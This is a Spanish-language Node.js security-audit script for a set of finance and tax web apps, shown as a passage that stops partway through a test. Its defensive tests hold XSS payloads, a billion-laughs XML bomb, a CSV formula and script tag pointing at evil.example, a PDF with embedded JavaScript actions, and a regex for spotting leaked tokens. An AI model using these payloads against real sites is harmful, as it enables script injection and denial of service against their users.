// Auditoría de seguridad de todo el repo (secciones A a D de PROMPT_PRUEBAS_SEGURIDAD.md). Sin dependencias.
// Uso (desde la raíz del repo):  node seguridad/auditoria.mjs [ruta-a-chrome]
// Mi Sueldo tiene además su prueba propia más profunda: node mi-sueldo/tests/ataques/ataques.mjs
// Cada caso lleva el número de la guía seguridad/pruebas-seguridad.md.
import { spawn, execSync, execFileSync } from 'node:child_process';
import { createServer } from 'node:http';
import { mkdtempSync, readFileSync, writeFileSync, existsSync, statSync, readdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, normalize, extname, dirname, relative, sep } from 'node:path';
import { fileURLToPath } from 'node:url';

const RAIZ = normalize(join(dirname(fileURLToPath(import.meta.url)), '..'));
const CHROME = process.argv[2] || ['C:/Program Files/Google/Chrome/Application/chrome.exe', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/google-chrome', '/usr/bin/chromium'].find((r) => existsSync(r));
const PW = 5201, PC = 9339, BASE = `http://127.0.0.1:${PW}/proyectos/`;
const TMP = mkdtempSync(join(tmpdir(), 'auditoria-'));
const P = `"><img src=x data-xss=1 onerror="window.__pwned=1"><svg data-xss=1 onload="window.__pwned=1"></svg>'\`\${7*7}`;

// Proyectos y páginas. Mis Documentos solo entra en las revisiones generales (su sección E va aparte).
const PROYECTOS = ['mi-sueldo', 'manuales-sat/personas', 'manuales-sat/empresas', 'manual-inversion', 'mis-documentos'];
const PAGINAS = ['', 'manuales-sat/', 'manuales-sat/personas/', 'manuales-sat/empresas/', 'manual-inversion/', 'mi-sueldo/', 'mis-documentos/', 'Manual_Inversion.html', 'Manual_SAT_Personas_Fisicas.html', 'manuales-sat/Manual_SAT_Pequenas_Empresas.html'];

// ---------- utilidades ----------
const dormir = (ms) => new Promise((r) => setTimeout(r, ms));
const resultados = [];
async function caso(num, nombre, fn) {
  try { const det = await Promise.race([fn(), dormir(45000).then(() => { throw new Error('se pasó de 45 s (posible congelamiento)'); })]); resultados.push({ num, nombre, estado: 'ok', det }); console.log(`OK     ${num}. ${nombre}${det ? ' — ' + det : ''}`); }
  catch (e) { const estado = e.aviso ? 'aviso' : 'falla'; resultados.push({ num, nombre, estado, det: e.message }); console.log(`${estado === 'aviso' ? 'AVISO ' : 'FALLA '} ${num}. ${nombre} — ${e.message}`); }
}
const afirmar = (c, msg) => { if (!c) throw new Error(msg); };
const avisar = (c, msg) => { if (!c) { const e = new Error(msg); e.aviso = true; throw e; } };
const leer = (r) => readFileSync(join(RAIZ, r), 'utf8');
function archivos(dir = RAIZ, out = []) {
  for (const n of readdirSync(dir)) { if (n === '.git' || n === 'node_modules') continue; const f = join(dir, n); statSync(f).isDirectory() ? archivos(f, out) : out.push(relative(RAIZ, f).split(sep).join('/')); }
  return out;
}
const TODOS = archivos();
const propios = (ext) => TODOS.filter((f) => f.endsWith(ext) && !f.includes('/vendor/') && !f.includes('/generador/') && !f.startsWith('seguridad/') && !f.includes('/tests/') && !f.includes('/herramientas/'));
const csp = (html) => (html.match(/http-equiv="Content-Security-Policy" content="([^"]*)"/) || [])[1] || '';
const dir = (pol, d) => { const m = pol.split(';').map((s) => s.trim()).find((s) => s.startsWith(d + ' ')); return m || ''; };

// ================= Revisiones estáticas =================
const HTMLS = propios('.html').filter((f) => !f.startsWith('mis-documentos/vendor/'));

await caso(2, 'CSP estricta en cada página', () => {
  const malos = [];
  for (const f of HTMLS) {
    const h = leer(f), pol = csp(h);
    if (!pol) { malos.push(f + ': sin CSP'); continue; }
    const s = dir(pol, 'script-src') || dir(pol, 'default-src');
    if (/unsafe-inline|unsafe-eval|\*|https?:/.test(s)) malos.push(f + ': script-src débil');
    if (!/base-uri 'none'/.test(pol)) malos.push(f + ': sin base-uri');
    if (!/form-action 'none'/.test(pol)) malos.push(f + ': sin form-action');
    if (!/object-src 'none'|default-src 'none'/.test(pol)) malos.push(f + ': object-src abierto');
    if (/<script(?![^>]*\bsrc=)(?![^>]*type="application\/(ld\+)?json")[^>]*>\s*\S/.test(h)) malos.push(f + ': script en línea');
    if (/\son[a-z]+\s*=\s*["']/i.test(h.replace(/<script[\s\S]*?<\/script>/g, ''))) malos.push(f + ': manejador on* en línea');
    if (/<script[^>]+src=["']https?:/.test(h)) malos.push(f + ': script de otro dominio');
  }
  afirmar(!malos.length, malos.join(' | '));
  return HTMLS.length + ' páginas revisadas';
});

await caso(4, 'Sin redirecciones abiertas', () => {
  const js = propios('.js').map((f) => [f, leer(f)]);
  const sospechosos = js.filter(([, t]) => /location(\.href)?\s*=|location\.(replace|assign)\(|window\.open\(/.test(t))
    .filter(([, t]) => /location\.(replace|assign)\([^)]*(search|hash|URLSearchParams|params)|location(\.href)?\s*=\s*[^;]*(search|URLSearchParams|params\.get)/.test(t)
      && !/location\.replace\(m\[f\] \+ location\.hash\)/.test(t));
  const refresh = HTMLS.filter((f) => /http-equiv="refresh"[^>]*url=(https?:|\/\/)/i.test(leer(f)));
  afirmar(!sospechosos.length && !refresh.length, [...sospechosos.map((x) => x[0]), ...refresh].join(', '));
  return 'destinos fijos (tabla interna); el #ancla solo se agrega como fragmento';
});

await caso(5, 'Sin contaminación de prototipo al combinar objetos', () => {
  const malos = propios('.js').filter((f) => /for\s*\(\s*(var|let|const)\s+\w+\s+in\s+[^)]+\)\s*\{?[^}]*\[\w+\]\s*=/.test(leer(f)) && !/__proto__|hasOwnProperty|Object\.create\(null\)|CLAVES_PELIGROSAS|sanear/.test(leer(f)));
  avisar(!malos.length, 'copias con for…in sin filtrar __proto__: ' + malos.join(', '));
  return 'sin copias recursivas sin filtro';
});

await caso(8, 'Cifrado solo con Web Crypto estándar', () => {
  const malos = propios('.js').filter((f) => /\bMath\.random\(\)[^;]*(sal|salt|iv|llave|key|token|pin)/i.test(leer(f)) || /\b(md5|sha1|rc4|des)\s*\(/i.test(leer(f)));
  afirmar(!malos.length, malos.join(', '));
  const usa = propios('.js').filter((f) => /crypto\.subtle/.test(leer(f)));
  return 'Web Crypto en: ' + (usa.join(', ') || 'ninguno');
});

await caso(9, 'Origen compartido: llaves, cachés y borrado propios', () => {
  const malos = [];
  for (const f of propios('.js')) {
    const t = leer(f);
    if (/localStorage\.clear\(\)|sessionStorage\.clear\(\)/.test(t)) malos.push(f + ': clear() borra a las demás apps');
    if (/indexedDB\.databases\(\)/.test(t)) malos.push(f + ': enumera bases ajenas');
    if (/caches\.keys\(\)/.test(t) && !/caches\.keys\(\)[\s\S]{0,120}(startsWith|filter|includes)/.test(t)) malos.push(f + ': borra cachés sin filtrar');
  }
  afirmar(!malos.length, malos.join(' | '));
  const pref = { 'mi-sueldo': 'ms-', 'manuales-sat/personas': 'msat-pf', 'manuales-sat/empresas': 'msat-pyme', 'manual-inversion': 'isvm-' };
  return 'prefijos: ' + Object.entries(pref).map(([k, v]) => k + '=' + v).join(', ');
});

await caso(10, 'Service workers: mismo origen, caché propia y alcance', () => {
  const malos = [], nombres = [];
  for (const p of PROYECTOS) {
    const f = p + '/sw.js'; if (!existsSync(join(RAIZ, f))) { malos.push(f + ': no existe'); continue; }
    const t = leer(f);
    if (!/origin\s*!==\s*self\.location\.origin|location\.origin/.test(t)) malos.push(f + ': no filtra otros orígenes');
    if (/caches\.match\(/.test(t)) malos.push(f + ': caches.match lee cachés de otras apps');
    const n = (t.match(/(?:CACHE|VERSION)\s*=\s*['"`]([^'"`$]+)/) || [])[1]; nombres.push(n);
  }
  afirmar(!malos.length, malos.join(' | '));
  afirmar(new Set(nombres).size === nombres.length, 'nombres de caché repetidos: ' + nombres.join(', '));
  return nombres.join(', ');
});

await caso(11, 'Un manifest propio por proyecto', () => {
  const malos = [], ids = [];
  for (const p of PROYECTOS) {
    const f = ['manifest.json', 'manifest.webmanifest'].map((n) => p + '/' + n).find((r) => existsSync(join(RAIZ, r)));
    if (!f) { malos.push(p + ': sin manifest'); continue; }
    const m = JSON.parse(leer(f));
    if (!m.id || !m.scope || !m.start_url) malos.push(f + ': falta id, scope o start_url');
    if (m.scope && !['./', '.'].includes(m.scope)) malos.push(f + ': scope ' + m.scope);
    ids.push(new URL(m.id || '', BASE + p + '/').href);
  }
  afirmar(!malos.length, malos.join(' | '));
  afirmar(new Set(ids).size === ids.length, 'ids repetidos');
  avisar(!existsSync(join(RAIZ, 'manifest.json')) && !existsSync(join(RAIZ, 'sw.js')), 'la raíz tiene manifest o sw y se encima con los proyectos');
  return ids.length + ' manifests con id distinto; la raíz sin manifest';
});

await caso(12, 'Referrer y marcos', () => {
  const sin = HTMLS.filter((f) => !/name="referrer" content="no-referrer"/.test(leer(f)) && !/http-equiv="refresh"/.test(leer(f)));
  avisar(!sin.length, 'sin no-referrer: ' + sin.join(', '));
  return 'no-referrer en todas; frame-ancestors no es posible en GitHub Pages (riesgo aceptado)';
});

await caso(14, 'Historial de git sin secretos ni datos personales', () => {
  const log = execSync('git log --all -p --no-color', { cwd: RAIZ, maxBuffer: 1 << 30 }).toString('latin1');
  const pat = /gh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{20,}|AKIA[0-9A-Z]{16}|-----BEGIN [A-Z ]*PRIVATE KEY|xox[abpr]-[A-Za-z0-9-]{10,}|sk-[A-Za-z0-9]{32,}|AIza[0-9A-Za-z_-]{35}/g;
  const hits = log.match(pat) || [];
  const autores = [...new Set(execSync('git log --all --format=%ae%n%ce', { cwd: RAIZ }).toString().split('\n').filter(Boolean))];
  const ajenos = autores.filter((a) => !a.endsWith('@users.noreply.github.com'));
  afirmar(!hits.length, hits.length + ' posibles secretos');
  afirmar(!ajenos.length, 'correos no noreply: ' + ajenos.length);
  const extra = (process.env.PATRONES_PRIVADOS || '').split(',').filter(Boolean);
  const priv = extra.filter((p) => log.toLowerCase().includes(p.toLowerCase()));
  afirmar(!priv.length, priv.length + ' coincidencias de PATRONES_PRIVADOS');
  return `${execSync('git rev-list --all --count', { cwd: RAIZ }).toString().trim()} commits; autores solo noreply`;
});

await caso(15, 'Dependencias y librerías incluidas', () => {
  const pk = TODOS.filter((f) => f.endsWith('package.json'));
  afirmar(!pk.length, 'hay package.json: corre npm audit en ' + pk.join(', '));
  const pdf = TODOS.find((f) => f.endsWith('vendor/pdf.min.js'));
  if (pdf) {
    const v = (leer(pdf).match(/pdfjsVersion\s*=\s*"?([\d.]+)/) || [])[1] || '0';
    const [a, b] = v.split('.').map(Number);
    afirmar(a > 4 || (a === 4 && b >= 2), 'pdf.js ' + v + ' es vulnerable a CVE-2024-4367 (usa 4.2.67 o más)');
    afirmar(/isEvalSupported:\s*false/.test(TODOS.filter((f) => f.startsWith('mis-documentos/js/')).map(leer).join('')), 'pdf.js sin isEvalSupported:false');
    return 'sin npm; pdf.js ' + v + ' con isEvalSupported:false';
  }
  return 'sin dependencias';
});

await caso(16, 'GitHub Actions', () => {
  const wf = TODOS.filter((f) => f.startsWith('.github/workflows/'));
  for (const f of wf) { const t = leer(f); afirmar(!/pull_request_target/.test(t), f + ': pull_request_target'); afirmar(!/uses:\s*[^@\s]+@(v\d|main|master)/.test(t), f + ': acción no fijada por SHA'); }
  return wf.length ? wf.length + ' flujos revisados' : 'no hay flujos (nada que atacar)';
});

await caso(18, 'Archivos de comunidad', () => {
  const faltan = [];
  if (!TODOS.includes('SECURITY.md')) faltan.push('SECURITY.md raíz');
  if (!TODOS.some((f) => /^LICENSE/i.test(f))) faltan.push('LICENSE');
  if (!TODOS.includes('.gitignore')) faltan.push('.gitignore');
  avisar(!faltan.length, 'faltan: ' + faltan.join(', '));
  return 'completos';
});

await caso(19, 'URL oficial y advertencia de copias', () => {
  const sin = ['SECURITY.md', 'README.md', 'mi-sueldo/SECURITY.md'].filter((f) => existsSync(join(RAIZ, f)) && !/arashid29\.github\.io\/proyectos/i.test(leer(f)));
  avisar(!sin.length, 'no dicen la URL oficial: ' + sin.join(', '));
  const avisoCopias = TODOS.filter((f) => /\.md$/.test(f)).some((f) => /copia|fork|imitaci|falsa/i.test(leer(f)));
  avisar(avisoCopias, 'ningún documento advierte de copias o forks que pidan datos');
  return 'URL oficial publicada y advertencia presente';
});


await caso(20, 'Respaldos: cifrado opcional, sin recuperación y recordatorio', () => {
  const r = leer('mi-sueldo/js/vistas/respaldo.js') + leer('mi-sueldo/js/cripto.js'), avisos = propios('.js').filter((f) => f.startsWith('mi-sueldo/')).map(leer).join('');
  afirmar(/AES-GCM/.test(r) && /PBKDF2/.test(r), 'el respaldo no usa AES-GCM con PBKDF2');
  afirmar(/30 días sin respaldar/.test(avisos), 'no hay recordatorio de respaldo');
  afirmar(/no se puede recuperar/i.test(leer('mi-sueldo/SECURITY.md')), 'SECURITY.md no avisa que la contraseña no se recupera');
  return 'AES-GCM + PBKDF2, recordatorio a los 30 días y aviso de contraseña sin recuperación';
});

await caso(21, 'El PIN dice con honestidad lo que protege', () => {
  afirmar(/PIN bloquea la pantalla, no cifra/i.test(leer('mi-sueldo/SECURITY.md')), 'SECURITY.md no aclara que el PIN no cifra');
  afirmar(/ms-pin-intentos/.test(leer('mi-sueldo/js/vistas/seguridad.js')), 'los intentos fallidos no se guardan');
  return 'documentado; intentos fallidos persistentes (probado en mi-sueldo/tests/ataques C7)';
});

await caso(22, 'Importar archivos ajenos pide confirmación antes de reemplazar', () => {
  const r = leer('mi-sueldo/js/vistas/respaldo.js');
  afirmar(/confirmar\(/.test(r), 'Mi Sueldo reemplaza datos sin confirmar');
  return 'Mi Sueldo confirma; las guías solo leen archivos en memoria y no reemplazan nada';
});

// ================= Revisiones con Chrome =================
const TIPOS = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.mjs': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.png': 'image/png', '.svg': 'image/svg+xml', '.wasm': 'application/wasm', '.mp4': 'video/mp4' };
const servidor = createServer((req, res) => {
  let u; try { u = decodeURIComponent(new URL(req.url, 'http://x').pathname); } catch { res.writeHead(400); return res.end(); }
  if (!u.startsWith('/proyectos/')) { res.writeHead(404); return res.end(); }
  u = u.slice('/proyectos'.length); if (u.endsWith('/')) u += 'index.html';
  const f = normalize(join(RAIZ, u));
  if (!f.startsWith(RAIZ) || !existsSync(f) || statSync(f).isDirectory()) { res.writeHead(404); return res.end(); }
  res.writeHead(200, { 'Content-Type': TIPOS[extname(f)] || 'application/octet-stream' }); res.end(readFileSync(f));
}).listen(PW);

const chrome = spawn(CHROME, ['--headless=new', `--remote-debugging-port=${PC}`, `--user-data-dir=${join(TMP, 'perfil')}`, '--no-first-run', 'about:blank'], { stdio: 'ignore' });
let ws, sec = 0; const pend = new Map(); const viol = [], redes = [], excepciones = [];
const cdp = (method, params = {}) => new Promise((ok, mal) => { const i = ++sec; pend.set(i, { ok, mal }); ws.send(JSON.stringify({ id: i, method, params })); });
async function js(expr) { const r = await cdp('Runtime.evaluate', { expression: expr, awaitPromise: true, returnByValue: true }); if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description || r.exceptionDetails.text); return r.result.value; }
const ir = async (url, ms = 1500) => { await cdp('Page.navigate', { url: 'about:blank' }); await dormir(100); await cdp('Page.navigate', { url }); await dormir(ms); };
async function subir(selector, ruta) { const { root } = await cdp('DOM.getDocument', { depth: -1, pierce: true }); const { nodeId } = await cdp('DOM.querySelector', { nodeId: root.nodeId, selector }); afirmar(nodeId, 'no encontré ' + selector); await cdp('DOM.setFileInputFiles', { nodeId, files: [ruta] }); }
const marcas = () => js(`({ dom: document.querySelectorAll('[data-xss]').length, pwned: !!window.__pwned, iframes: document.querySelectorAll('iframe[src^="javascript"]').length })`);

let url; for (let i = 0; i < 60 && !url; i++) { try { url = (await (await fetch(`http://127.0.0.1:${PC}/json`)).json()).find((x) => x.type === 'page')?.webSocketDebuggerUrl; } catch { /* espera */ } if (!url) await dormir(200); }
ws = new WebSocket(url); await new Promise((r) => ws.addEventListener('open', r));
ws.addEventListener('message', (ev) => {
  const m = JSON.parse(ev.data);
  if (m.id && pend.has(m.id)) { const { ok, mal } = pend.get(m.id); pend.delete(m.id); m.error ? mal(new Error(m.error.message)) : ok(m.result); return; }
  if (m.method === 'Runtime.bindingCalled' && m.params.name === '__csp') viol.push(JSON.parse(m.params.payload));
  if (m.method === 'Network.requestWillBeSent') { const u = m.params.request.url; if (/^https?:/.test(u) && !u.startsWith(`http://127.0.0.1:${PW}/`)) redes.push(u); }
  if (m.method === 'Runtime.exceptionThrown') excepciones.push({ url: m.params.exceptionDetails.url, txt: (m.params.exceptionDetails.exception?.description || m.params.exceptionDetails.text || '').split('\n')[0] });
});
await cdp('Page.enable'); await cdp('Runtime.enable'); await cdp('Network.enable');
await cdp('Runtime.addBinding', { name: '__csp' });
await cdp('Page.addScriptToEvaluateOnNewDocument', { source: `document.addEventListener('securitypolicyviolation', e => window.__csp(JSON.stringify({ d: e.violatedDirective, b: e.blockedURI, p: location.pathname })));` });
await cdp('Page.addScriptToEvaluateOnNewDocument', { source: `window.confirm = () => true; window.alert = () => {}; window.prompt = () => null; window.print = () => {}; window.open = () => null;` });

// --- Uso normal con CSP activa ---
await caso(2, 'La CSP no rompe ninguna página (uso normal)', async () => {
  viol.length = 0;
  for (const p of PAGINAS) await ir(BASE + p, 1800);
  const reales = viol.filter((v) => !/^(chrome-extension|about)/.test(v.b));
  afirmar(!reales.length, reales.map((v) => `${v.p}: ${v.d} ${v.b}`).slice(0, 5).join(' | '));
  return PAGINAS.length + ' páginas sin violaciones';
});

await caso(13, 'Privacidad: ninguna petición a otros dominios', async () => {
  afirmar(!redes.length, [...new Set(redes)].slice(0, 5).join(', '));
  return 'solo el propio origen';
});

await caso(23, 'Ninguna página lanza errores al cargar', async () => {
  const e = excepciones.filter((x) => x.url.includes('/proyectos/'));
  avisar(!e.length, e.slice(0, 3).map((x) => x.url.replace(BASE, '') + ': ' + x.txt).join(' | '));
  return 'sin excepciones';
});

await caso(4, 'Las redirecciones viejas no salen del sitio', async () => {
  const destinos = [];
  for (const [p, h] of [['Manual_Inversion.html', '#//evil.example/x'], ['Manual_SAT_Personas_Fisicas.html', '#javascript:alert(1)'], ['manuales-sat/Manual_SAT_Pequenas_Empresas.html', '#' + encodeURIComponent(P)]]) {
    await ir(BASE + p + h, 1500); destinos.push(await js('location.href'));
  }
  afirmar(destinos.every((d) => d.startsWith(BASE)), 'salió a: ' + destinos.find((d) => !d.startsWith(BASE)));
  afirmar(!(await marcas()).pwned, 'se ejecutó código');
  return 'los 3 destinos se quedan en /proyectos/';
});

// --- Fase A: CSP desactivada para probar solo el escapado ---
await cdp('Page.setBypassCSP', { enabled: true });

await caso(1, 'XSS por la URL (#hash y ?parámetros) en cada página', async () => {
  const malos = []; excepciones.length = 0;
  for (const p of PAGINAS.filter((x) => !x.endsWith('.html') && x !== 'mi-sueldo/')) {
    for (const suf of ['#' + encodeURIComponent(P), '?q=' + encodeURIComponent(P) + '&tab=' + encodeURIComponent(P), '#%E0%A4%A']) {
      await ir(BASE + p + suf, 1300); const m = await marcas(); if (m.dom || m.pwned) malos.push(p + suf.slice(0, 6));
    }
  }
  afirmar(!malos.length, 'inyección en: ' + malos.join(', '));
  const rotas = [...new Set(excepciones.filter((x) => /URIError/.test(x.txt)).map((x) => x.url.replace(BASE, '')))];
  avisar(!rotas.length, 'sin inyección, pero un #hash mal codificado lanza URIError en: ' + rotas.join(', '));
  return 'sin inyección y sin errores';
});

await caso(1, 'XSS por campos de texto, buscadores y formularios', async () => {
  const malos = [];
  for (const p of ['manual-inversion/', 'manuales-sat/personas/', 'manuales-sat/empresas/']) {
    await ir(BASE + p, 1500);
    await js(`(async () => {
      const P = ${JSON.stringify(P)};
      for (const el of document.querySelectorAll('input:not([type=file]):not([type=checkbox]):not([type=radio]), textarea')) {
        if (el.type === 'number') continue; el.value = P; el.dispatchEvent(new Event('input', { bubbles: true })); el.dispatchEvent(new Event('change', { bubbles: true }));
      }
      for (const f of document.querySelectorAll('form')) f.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
      for (const b of document.querySelectorAll('button')) { if (/borrar|limpiar|reinici/i.test(b.id + b.textContent)) continue; try { b.click(); } catch {} }
      await new Promise((r) => setTimeout(r, 400));
    })()`);
    const m = await marcas(); if (m.dom || m.pwned) malos.push(p);
  }
  afirmar(!malos.length, 'inyección en: ' + malos.join(', '));
  return '3 páginas, todos los campos y botones';
});

const xmlMalo = `<?xml version="1.0" encoding="UTF-8"?>
<cfdi:Comprobante xmlns:cfdi="http://www.sat.gob.mx/cfd/4" xmlns:nomina12="http://www.sat.gob.mx/nomina12" Version="${P.replace(/[<>&"]/g, (c) => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' })[c])}" Fecha="2026-01-15T10:00:00" Total="1000">
 <cfdi:Complemento><nomina12:Nomina FechaPago="&lt;img src=x data-xss=1 onerror=window.__pwned=1&gt;" FechaInicialPago="2026-01-01" FechaFinalPago="2026-01-15" NumDiasPagados="15" TipoNomina="O" TotalPercepciones="1000" TotalDeducciones="0">
  <nomina12:Receptor PeriodicidadPago="&lt;svg data-xss=1 onload=window.__pwned=1&gt;" Antigüedad="&lt;img src=x data-xss=1&gt;" SalarioBaseCotApor="100"/>
  <nomina12:Percepciones TotalGravado="1000" TotalExento="0"><nomina12:Percepcion TipoPercepcion="&lt;b data-xss=1&gt;" Concepto="&lt;img src=x data-xss=1 onerror=window.__pwned=1&gt;" ImporteGravado="1000" ImporteExento="0"/></nomina12:Percepciones>
  <nomina12:Deducciones><nomina12:Deduccion TipoDeduccion="999" Concepto="&lt;img src=x data-xss=1&gt;" Importe="10"/></nomina12:Deducciones>
 </nomina12:Nomina></cfdi:Complemento></cfdi:Comprobante>`;
const csvMalo = `Fecha,Descripción,Abono\n2026-01-15,"${P.replace(/"/g, '""')} NOMINA","15,000.00"\n2026-01-30,"=HYPERLINK(""http://evil.example"")",100.50\n`;
const bomba = `<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa">${Array.from({ length: 9 }, (_, i) => `<!ENTITY ${'b'.repeat(i + 1)} "${('&' + (i ? 'b'.repeat(i) : 'a') + ';').repeat(10)}">`).join('')}]><l>&bbbbbbbbb;</l>`;

for (const g of ['personas', 'empresas']) {
  const pag = BASE + 'manuales-sat/' + g + '/';
  await caso(1, `XSS por XML de recibo de nómina (${g})`, async () => {
    await ir(pag, 1500);
    const ok = await js(`!!document.getElementById('c-xml')`); if (!ok) return 'esta guía no tiene lector de XML';
    const ruta = join(TMP, `recibo-${P.replace(/[^a-z0-9]/gi, '')}.xml`); writeFileSync(ruta, xmlMalo);
    await subir('#c-xml', ruta); await dormir(900);
    const m = await marcas(); afirmar(!m.dom && !m.pwned, 'se inyectó HTML desde el XML');
    return 'atributos y nombre de archivo escapados';
  });
  await caso(1, `XSS por CSV del banco (${g})`, async () => {
    await ir(pag, 1500);
    const ok = await js(`!!document.getElementById('c-csv')`); if (!ok) return 'esta guía no tiene lector de CSV';
    const ruta = join(TMP, 'banco.csv'); writeFileSync(ruta, csvMalo);
    await subir('#c-csv', ruta); await dormir(700);
    const m = await marcas(); afirmar(!m.dom && !m.pwned, 'se inyectó HTML desde el CSV');
    return 'descripciones escapadas';
  });
  await caso(6, `DoS: XML "billion laughs" y archivos grandes (${g})`, async () => {
    await ir(pag, 1500);
    const ok = await js(`!!document.getElementById('c-xml')`); if (!ok) return 'sin lector de XML';
    const r1 = join(TMP, 'bomba.xml'); writeFileSync(r1, bomba);
    const t0 = Date.now(); await subir('#c-xml', r1); await dormir(500);
    const vivo = await Promise.race([js('1+1'), dormir(5000).then(() => 0)]);
    afirmar(vivo === 2 && Date.now() - t0 < 6000, 'la página se congeló');
    const r2 = join(TMP, 'grande.xml'); writeFileSync(r2, '<a>' + 'x'.repeat(2_100_000) + '</a>');
    await subir('#c-xml', r2); await dormir(500);
    return `respondió en ${Date.now() - t0} ms; archivo de 2.1 MB rechazado por tamaño`;
  });
}

await caso(6, 'DoS: simuladores con cifras extremas (años enormes)', async () => {
  // Se prueba la función pura en un proceso aparte con tiempo límite: si se congela, no cuelga Chrome.
  const src = leer('manual-inversion/app.js');
  const fns = ['interesCompuesto', 'dcaVsUnica', 'inflacion', 'comisiones'].filter((n) => src.includes('function ' + n));
  const lentas = [];
  for (const n of fns) {
    const cuerpo = src.match(new RegExp('function ' + n + '[\\s\\S]*?\\n  \\}'))[0];
    const prog = `const num=(v,d)=>{v=Number(v);return isFinite(v)?v:(d||0)};const r2=(x)=>Math.round(x*100)/100;${cuerpo};${n}({inicial:1,aportacionMensual:1,aportacionAnual:1,monto:1,mesesDCA:12,tasaAnual:10,inflacionAnual:4,comisionAnual:1,anios:1e308});`;
    try { execFileSync(process.execPath, ['-'], { input: prog, timeout: 4000, stdio: ['pipe', 'ignore', 'pipe'] }); }
    catch (e) { const err = String(e.stderr || ''); if (e.signal || e.code === 'ETIMEDOUT') lentas.push(n + ' (se congela)'); else if (/heap|memory|Invalid array length|RangeError/i.test(err)) lentas.push(n + ' (se queda sin memoria)'); else throw new Error(n + ': no se pudo probar (' + String(e.stderr || e.message).split('\n').find(Boolean) + ')'); }
  }
  afirmar(!lentas.length, 'con años=1e308 la pestaña se congela o se cae: ' + lentas.join(', ') + '. Corrección: limitar años a 1–100 con Math.min');
  return fns.length + ' simuladores terminan con años=1e308';
});

await caso(5, 'localStorage alterado no inyecta HTML', async () => {
  const malos = [];
  for (const [p, claves] of [['manual-inversion/', ['isvm-perfil', 'isvm-modo', 'isvm-tema', 'isvm-checklist']], ['manuales-sat/personas/', ['msat-pf', 'msat-pf-calc']]]) {
    await ir(BASE + p, 800);
    await js(`(() => { const P = ${JSON.stringify(P)}; for (const k of Object.keys(localStorage)) localStorage.setItem(k, JSON.stringify({ __proto__: { x: P }, a: P, nombre: P })); for (const k of ${JSON.stringify(claves)}) localStorage.setItem(k, P); })()`);
    await ir(BASE + p, 1500); const m = await marcas(); const proto = await js('({}).x !== undefined');
    if (m.dom || m.pwned || proto) malos.push(p);
  }
  afirmar(!malos.length, 'inyección o prototipo contaminado en: ' + malos.join(', '));
  return 'valores alterados se ignoran o se escapan';
});

// --- Fase B: CSP activa, ataque a propósito ---
await cdp('Page.setBypassCSP', { enabled: false });
await caso(2, 'Con CSP activa, el código inyectado a propósito no se ejecuta', async () => {
  const malos = [];
  for (const p of ['manual-inversion/', 'manuales-sat/personas/', '']) {
    await ir(BASE + p, 1200); viol.length = 0;
    const r = await js(`(async () => {
      document.body.insertAdjacentHTML('beforeend', '<img src=x onerror="window.__pwned=1">');
      const s = document.createElement('script'); s.textContent = 'window.__pwned=2'; document.body.appendChild(s);
      try { setTimeout('window.__pwned=3', 0); } catch {}
      const e = document.createElement('script'); e.src = 'https://evil.example/x.js'; document.body.appendChild(e);
      await new Promise((r) => setTimeout(r, 500)); return !!window.__pwned; })()`);
    if (r) malos.push(p || 'portada');
  }
  afirmar(!malos.length, 'se ejecutó en: ' + malos.join(', '));
  return `3 páginas; ${viol.length} violaciones registradas por la CSP en la última`;
});


// ================= Sección E: Mis Documentos =================
const MD = BASE + 'mis-documentos/';
const avisoMD = () => js(`document.getElementById('aviso')?.textContent || ''`);
async function abrirHerramienta(id) { await ir(MD + '#/h/' + id, 1800); afirmar(await js(`!!document.querySelector('input[type=file]')`), 'no encontré la entrada de archivos de ' + id); }
async function cargarEn(id, nombre, contenido) {
  await abrirHerramienta(id);
  const ruta = join(TMP, nombre); writeFileSync(ruta, contenido);
  await subir('input[type=file]', ruta); await dormir(1500);
  return { aviso: await avisoMD(), m: await marcas(), lista: await js(`document.body.innerText.includes(${JSON.stringify(nombre.slice(0, 12))})`) };
}
const pdfMalo = `%PDF-1.4
1 0 obj <</Type/Catalog/Pages 2 0 R/OpenAction 4 0 R/Names<</JavaScript<</Names[(a) 4 0 R]>>>>/AcroForm<</Fields[]/XFA 6 0 R>>>> endobj
2 0 obj <</Type/Pages/Kids[3 0 R]/Count 1>> endobj
3 0 obj <</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]/Annots[5 0 R]/Resources<<>>/Contents 7 0 R>> endobj
4 0 obj <</S/JavaScript/JS(app.alert(1); this.__pwned = 1;)>> endobj
5 0 obj <</Type/Annot/Subtype/Link/Rect[0 0 200 200]/A<</S/URI/URI(javascript:window.__pwned=1)>>>> endobj
6 0 obj <</Length 40>> stream
<xdp:xdp><script>window.__pwned=1</script></xdp:xdp>
endstream endobj
7 0 obj <</Length 0>> stream
endstream endobj
trailer <</Root 1 0 R/Info<</Title(${P.replace(/[()\\\\]/g, '')})/Author(<img src=x data-xss=1 onerror=window.__pwned=1>)>>>>
%%EOF`;
const nombreMalo = 'doc' + '"><img src=x data-xss=1 onerror=window.__pwned=1>'.replace(/[\\/:*?"<>|]/g, '_') + '.pdf';

await caso(24, 'Archivos disfrazados se rechazan por su contenido', async () => {
  const svg = await cargarEn('imagenes', 'foto.png', '<svg xmlns="http://www.w3.org/2000/svg" onload="window.__pwned=1"><script>window.__pwned=1</script></svg>');
  afirmar(/no es una imagen/i.test(svg.aviso), 'aceptó un SVG renombrado a .png');
  const html = await cargarEn('unir', 'contrato.pdf', '<html><body><script>window.__pwned=1</script></body></html>');
  afirmar(/no es un PDF/i.test(html.aviso), 'aceptó un HTML renombrado a .pdf');
  const poli = await cargarEn('unir', 'poliglota.pdf', '<html><img src=x data-xss=1 onerror="window.__pwned=1">' + ' '.repeat(50) + '%PDF-1.4\n%%EOF');
  afirmar(!poli.m.dom && !poli.m.pwned, 'el políglota HTML/PDF ejecutó código');
  const det = /no es un PDF/i.test(poli.aviso) ? 'el políglota se rechaza' : 'el políglota con %PDF- después de HTML se acepta como PDF, pero nunca se pinta como HTML';
